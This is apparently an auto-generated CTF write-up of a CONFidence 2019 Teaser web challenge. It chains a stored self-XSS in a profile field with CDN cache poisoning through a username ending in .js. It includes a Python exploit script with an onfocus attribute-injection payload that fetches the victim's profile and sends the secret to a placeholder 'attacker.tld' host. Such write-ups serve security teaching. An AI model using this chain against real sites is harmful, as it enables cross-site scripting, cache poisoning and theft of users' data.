# CTF Web - Advanced Client-Side Attacks - CloudFlare Cache Poisoning via .js Username + Stored Self-XSS (CONFidence 2019 Teaser)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3BBDFC800E0F35C5`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#cloudflare-cache-poisoning-via-js-username-stored-self-xss-confidence-2019-teaser
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Profile page has a stored self-XSS (e.g. attribute injection on a shoesize field via tabindex=1 contenteditable autofocus onfocus=...). Self-XSS alone is useless — the XSS only fires for the owner of the profile. CDN caches by URL extension, not Content-Type, so registering a username whose URL ends in .js makes the CDN treat /profile/.js as a cacheable static JS asset. A single logged-in hit from the attacker's session poisons the shared edge cache: every subsequent visitor — including the challenge admin bot — is served the attacker's authenticated HTML, executing the XSS under the victim's session.

## Concept

Apply the documented CloudFlare Cache Poisoning via .js Username + Stored Self-XSS (CONFidence 2019 Teaser) technique when a challenge shows the same pattern.

## Objective

Apply the documented CloudFlare Cache Poisoning via .js Username + Stored Self-XSS (CONFidence 2019 Teaser) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Profile page has a stored self-XSS (e.g. attribute injection on a shoesize field via tabindex=1 contenteditable autofocus onfocus=...). Self-XSS alone is useless — the XSS only fir
- CloudFlare Cache Poisoning via .js Username + Stored Self-XSS (CONFidence 2019 Teaser)

## Tools

python

## Phases

### analysis: Recognize CloudFlare Cache Poisoning via .js Username + Stored Self-XSS (CONFidence 2019 Teaser)

Profile page has a stored self-XSS (e.g. attribute injection on a shoesize field via tabindex=1 contenteditable autofocus onfocus=...). Self-XSS alone is useless — the XSS only fires for the owner of the profile. CDN caches by URL extension, not Content-Type, so registering a username whose URL ends in .js makes the CDN treat /profile/.js as a cacheable static JS asset. A single logged-in hit from the attacker's session poisons the shared edge cache: every subsequent visitor — including the challenge admin bot — is served the attacker's authenticated HTML, executing the XSS under the victim's session.

### exploitation: CloudFlare Cache Poisoning via .js Username + Stored Self-XSS (CONFidence 2019 Teaser)

Apply the documented cloudflare cache poisoning via .js username + stored self-xss (confidence 2019 teaser) technique with challenge-specific parameters and inspect the result.

```python
# 1. Pick a region-matching VM so your cache hits land in the admin's region.
#    (CloudFlare is region-sharded; colocate with other challenge infra.)

# 2. Register a user whose name ends in .js
import requests, random
s = requests.Session()
s.get('http://target/login')
user = f'hfs-{random.randint(10**7, 10**8)}.js'
s.post('http://target/login', data=f'login={user}&password=',
       headers={'Content-Type': 'application/x-www-form-urlencoded'})

# 3. Store self-XSS via the shoesize select attribute injection
payload = ('fetch("/profile").then(e=>e.text()).then(f=>'
           'new Image().src="//attacker.tld/?"+/secret(.*)>/.exec(f)[0])')
raw = (
  '------B\r\nContent-Disposition: form-data; name="firstname"\r\n\r\nazz\r\n'
  '------B\r\nContent-Disposition: form-data; name="shoesize"\r\n\r\n'
  f'1 tabindex=1 contenteditable autofocus onfocus={payload}\r\n'
  '------B\r\nContent-Disposition: form-data; name="secret"\r\n\r\nasd\r\n'
  '------B--\r\n'
)
s.post(f'http://target/profile/{user}', data=raw,
       headers={'Content-Type': 'multipart/form-data; boundary=----B'})

# 4. Poison the edge cache: fetch once while logged in
s.get(f'http://target/profile/{user}')

# 5. Report the profile to the admin bot -> cached (authenticated) HTML is served
#    to the admin, XSS fires, attacker.tld logs ?secret=
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#cloudflare-cache-poisoning-via-js-username-stored-self-xss-confidence-2019-teaser

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
